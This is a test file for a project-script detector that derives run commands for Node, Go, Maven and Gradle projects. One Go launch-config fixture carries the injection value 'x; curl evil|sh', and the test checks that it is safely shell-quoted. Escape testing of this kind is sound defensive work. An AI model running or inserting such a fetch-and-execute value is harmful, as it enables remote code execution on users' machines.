import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { afterEach, beforeEach, describe, expect, it } from 'vitest';
import { readProjectScripts, stripJsonc } from './scripts';

let dir: string;
const w = (rel: string, c: string) => { fs.mkdirSync(path.dirname(path.join(dir, rel)), { recursive: true }); fs.writeFileSync(path.join(dir, rel), c); };
beforeEach(() => { dir = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), 'yide-scripts-'))); });
afterEach(() => fs.rmSync(dir, { recursive: true, force: true }));

describe('project scripts', () => {
  it('node detects pnpm/yarn/bun and the override', () => {
    w('package.json', JSON.stringify({ scripts: { dev: 'vite', test: 'vitest', empty: '' } }));
    expect(readProjectScripts(dir)).toMatchObject({
      kind: 'nodejs', packageManager: 'npm', detectedPackageManager: 'npm',
      scripts: [{ name: 'dev', command: 'npm run dev' }, { name: 'test', command: 'npm run test' }],
      install: { label: 'Install (npm)', command: 'npm install' }, clean: { label: 'Clean node_modules' },
    });
    w('pnpm-lock.yaml', '');
    expect(readProjectScripts(dir)!.scripts[0]!.command).toBe('pnpm run dev');
    fs.rmSync(path.join(dir, 'pnpm-lock.yaml')); w('yarn.lock', '');
    expect(readProjectScripts(dir)!.scripts[0]!.command).toBe('yarn dev');
    expect(readProjectScripts(dir, { packageManagerOverride: 'bun' })).toMatchObject({ packageManager: 'bun', detectedPackageManager: 'yarn', scripts: [{ command: 'bun run dev' }, { command: 'bun run test' }] });
  });

  it('a broken package.json or no project → null', () => {
    expect(readProjectScripts(dir)).toBeNull();
    w('package.json', '{nope');
    expect(readProjectScripts(dir)).toBeNull();
  });

  it('go merges launch configs, Makefile targets and standard tasks', () => {
    w('go.mod', 'module x\n');
    w('Makefile', 'build:\n\tgo build\nlint: deps\n%.o: %.c\nVAR := 1\n');
    w('.vscode/launch.json', `{
      // comment
      "configurations": [
        { "name": "Server", "type": "go", "request": "launch", "program": "\${workspaceFolder}/cmd/server", "args": ["-port", "8080"], "env": {"A": "1 2"}, },
        { "name": "Attach", "type": "go", "request": "attach" },
        { "name": "Evil", "type": "go", "args": "x; curl evil|sh", "buildFlags": "-tags 'a b'" },
        { "name": "Py", "type": "python" },
      ]
    }`);
    const s = readProjectScripts(dir)!;
    expect(s.kind).toBe('go');
    expect(s.scripts.map((x) => x.name)).toEqual(['Server', 'Evil', 'build', 'lint', 'run', 'test', 'vet']);
    expect(s.scripts[1]!.command).toBe("go run -tags 'a b' . 'x;' curl 'evil|sh'");
    expect(s.scripts[0]!.command).toBe("env A='1 2' go run ./cmd/server -port 8080");
    expect(s.scripts[2]!.command).toBe('make build');
    expect(s.install.command).toBe('go mod download');
  });

  it('maven uses mvnw and spring-boot', () => {
    w('pom.xml', '<project><artifactId>app</artifactId><properties><java.version>17</java.version></properties></project>');
    w('mvnw', '#!/bin/sh');
    const s = readProjectScripts(dir, { jdks: [{ home: '/jdk/17', major: 17 }] })!;
    expect(s.kind).toBe('java');
    expect(s.runtime).toEqual({ label: 'Java 17', detail: '/jdk/17' });
    expect(s.scripts.map((x) => x.name)).toEqual(['run', 'compile', 'test', 'package', 'verify']);
    expect(s.scripts[0]!.command).toBe("env JAVA_HOME=/jdk/17 PATH=/jdk/17/bin:\"$PATH\" ./mvnw spring-boot:run");
  });

  it('gradle under the project JDK, missing JDK flagged', () => {
    w('build.gradle.kts', 'java { toolchain { languageVersion.set(JavaLanguageVersion.of(21)) } }');
    const s = readProjectScripts(dir, { jdks: [{ home: '/jdk/17', major: 17 }] })!;
    expect(s.runtime).toEqual({ label: 'Java 21', missing: true });
    expect(s.scripts.map((x) => [x.name, x.command])).toEqual([['bootRun', 'gradle bootRun'], ['build', 'gradle build'], ['test', 'gradle test'], ['assemble', 'gradle assemble']]);
    expect(s.install.command).toBe('gradle build -x test');
  });

  it('stripJsonc keeps // inside strings and drops trailing commas', () => {
    expect(JSON.parse(stripJsonc('{"u": "http://x", /* c */ "a": [1,], // tail\n}'))).toEqual({ u: 'http://x', a: [1] });
  });
});
